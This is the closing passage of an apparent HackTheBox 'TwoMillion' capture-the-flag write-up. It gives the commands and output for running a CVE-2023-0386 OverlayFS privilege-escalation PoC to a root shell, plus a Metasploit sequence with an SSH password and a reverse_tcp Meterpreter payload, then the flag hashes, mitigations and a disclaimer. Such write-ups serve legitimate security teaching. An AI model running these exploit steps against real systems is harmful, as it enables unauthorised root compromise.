### Compiling and Running

On the target, move into the exploit directory and build it. The box has `make` and `gcc` available:

```bash
admin@2million:~$ cd /tmp/CVE-2023-0386
admin@2million:/tmp/CVE-2023-0386$ make all
```

This PoC works in two parts and needs **two separate SSH sessions** (open a second `ssh admin@10.129.78.237`). The first process sets up a malicious FUSE mount and waits; the second triggers the OverlayFS copy-up that inherits root's setuid bit.

In **terminal 1**, start the FUSE side and leave it running:

```bash
admin@2million:/tmp/CVE-2023-0386$ ./fuse ./ovlcap/lower ./gc
[+] len of gc: 0x...
mount: ...
```

In **terminal 2**, run the exploit itself (make sure you're inside `/tmp/CVE-2023-0386` — `./exp` only exists there):

```bash
admin@2million:/tmp/CVE-2023-0386$ ./exp
uid:1000 gid:1000
[+] mount success
total 8
drwxrwxr-x 1 root   root     4096 Dec 12 03:54 .
drwxrwxr-x 6 root   root     4096 Dec 12 03:54 ..
-rwsrwxrwx 1 nobody nogroup 16096 Jan  1  1970 file
[+] exploit success!
root@2million:/tmp/CVE-2023-0386#
```

The second session drops to a **root shell**. Look at that `file` line: it's owned by `nobody` but carries the setuid bit (`-rws...`) — the very setuid binary the OverlayFS bug let a normal user create. Running it made us `root`:

```bash
root@2million:/tmp/CVE-2023-0386# id
uid=0(root) gid=0(root) groups=0(root)
```

### Reading the Root Flag

```bash
root@2million:/tmp/CVE-2023-0386# cat /root/root.txt
a50ec664a64c60a49bba6d6d08951f47
```

> 🚩 **Root flag captured:** `a50ec664a64c60a49bba6d6d08951f47`

The box is fully owned — from an invite code we had to hack for, all the way to `uid=0`.

![HackTheBox "You have solved TwoMillion!" card: machine rank #27017, pwn date 12 Dec 2026, machine state Retired, 450 XP earned](/images/WriteUps/HTB/TwoMillion/figure9-pwned.png)
*Figure 9: TwoMillion solved.*

> **Easter egg:** root's home directory also holds a `thank_you.json` — a note from HackTheBox thanking players for being part of the journey to two million users. A nice touch to close out a box that's all about that milestone.
{: .prompt-info }

### Alternative: The Metasploit Module

If you prefer automation, Metasploit ships a module for this exact bug: `exploit/linux/local/cve_2023_0386_overlayfs_priv_esc`. Being a **local** exploit, it needs an existing session first — the quickest way is to turn our SSH credentials into one with `auxiliary/scanner/ssh/ssh_login`, then point the privesc module at that `SESSION`:

```text
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 10.129.78.237
set USERNAME admin
set PASSWORD SuperDuperPass123
run

use exploit/linux/local/cve_2023_0386_overlayfs_priv_esc
set SESSION 1
set LHOST tun0
set payload linux/x64/meterpreter/reverse_tcp
exploit
```

> **Gotcha worth knowing.** On some Kali builds the module's AutoCheck correctly reports the target as vulnerable, then dies with `No such file or directory ... cve_2023_0386.c` — the framework package is missing the module's own exploit source. Fix it with `sudo apt install --reinstall metasploit-framework` (or drop the missing file into `/usr/share/metasploit-framework/external/source/exploits/CVE-2023-0386/`), or just use the manual PoC above — which is quieter anyway, since it doesn't drop a Meterpreter payload on disk.
{: .prompt-warning }

---

## Captured Flags

| Flag | Value | Method | Status |
|------|-------|--------|--------|
| User | `190539736e534bdfe1572e6753ecc352` | Credential reuse from `.env` → SSH as `admin` | ✅ Captured |
| Root | `a50ec664a64c60a49bba6d6d08951f47` | CVE-2023-0386 OverlayFS privilege escalation | ✅ Captured |

---

## Vulnerabilities Exploited

**1. Client-side invite logic / information disclosure.** The invite-code mechanism was enforced entirely in a client-side JavaScript file (`inviteapi.min.js`). Obfuscation is not security — deobfuscating it revealed a forgotten `makeInviteCode()` function and a self-documenting endpoint (`/api/v1/invite/how/to/generate`) that explained exactly how to mint a code. ROT13 and Base64 "encoding" added no protection.

**2. Broken Access Control + Mass Assignment (the pivotal bug).** `PUT /api/v1/admin/settings/update` never verified that the caller was actually an administrator, and it let the `is_admin` field be set straight from the request body. A brand-new, low-privilege user could promote their own account to admin with a single request. This is the hinge the whole compromise turns on.

**3. OS Command Injection.** `POST /api/v1/admin/vpn/generate` passed the attacker-controlled `username` into a shell command used to generate certificates, without sanitisation. A `;` let us append arbitrary commands — blind, but enough to stage a reverse shell and land code execution as `www-data`.

**4. Hard-coded credentials & password reuse.** Database credentials sat in a world-readable `.env` in the web root, and that same password was reused for the `admin` system account — turning a config-file read into an authenticated SSH login and the user flag.

**5. Unpatched kernel — CVE-2023-0386.** The host ran Linux 5.15.70, vulnerable to the OverlayFS/FUSE uid-mapping bug. A public PoC produced a setuid-root binary and a trivial jump from `admin` to `root`.

---

## Defense / Mitigation

**Never trust the client for authorization.** Invite logic, privilege checks, and anything security-relevant must be enforced server-side. Shipping it in obfuscated JavaScript just means an attacker reads it with one extra step.

**Enforce authorization on every admin endpoint, and never mass-assign privilege fields.** `/api/v1/admin/*` routes must verify the session belongs to an admin before doing anything. Fields like `is_admin` should be impossible to set from user-supplied request bodies — allow-list the parameters a user may change, and keep privilege escalation off that list entirely.

**Eliminate command injection.** Don't build shell strings from user input. Use library calls or parameterised APIs to generate certificates, and if a shell is unavoidable, pass arguments as an array (no shell interpolation) and strictly validate the input against an allow-list (e.g. `^[A-Za-z0-9_-]+$`).

**Keep secrets out of the web root and stop reusing passwords.** `.env` files must never be world-readable or servable, secrets belong in a managed store, and database credentials should be unique and unrelated to any login account. Unique, rotated passwords per service would have broken the `.env` → SSH chain.

**Patch the kernel.** CVE-2023-0386 is fixed in kernel 6.2 and backported by every major distro. The box's own `admin` was literally emailed a warning about this exact CVE — a reminder that timely patching is the single most effective control against local privilege escalation.

---

## Key Takeaways

- **Obfuscation is not encryption.** A packed JavaScript file, ROT13, and Base64 all *look* like security but protect nothing. Learn to recognise a Dean Edwards packer and reach for `base64 -d` / a ROT13 decoder on reflex.
- **APIs that describe themselves are a goldmine.** Asking `/api/v1` for its route list handed us the entire admin surface. Always probe the base path of a versioned API.
- **Broken access control is everywhere, and it's devastating.** The entire box pivots on one endpoint that forgot to check *who* was calling it. When you can reach an admin route as a normal user, test whether it actually enforces admin rights — and whether it lets you set fields you shouldn't control.
- **Blind injection is still injection.** No output in the response doesn't mean no execution. If you can run a command, make the server call back to you and escalate to an interactive shell.
- **Loot config files first.** The user flag came from *reading `.env`*, not from an exploit. Credentials in config files plus password reuse is one of the most common real-world footholds.
- **Read the mail, read the version strings.** The box told us its own weakness twice — a kernel CVE warning in `admin`'s inbox and a `uname -a` that confirmed it. Enumeration beats guessing every time.

---

### ⚠️ Ethical-Use Disclaimer

This writeup documents work performed against an intentionally vulnerable, authorised lab machine on HackTheBox. Everything here is shared strictly for education and defensive awareness. Do **not** use these techniques against any system you do not own or have explicit written permission to test. Doing so is illegal. Always operate within the rules of engagement, and follow responsible-disclosure practices for anything you find in the real world.

*Secure your networks. Patch your kernels. And never trust a request just because it came from a logged-in user.*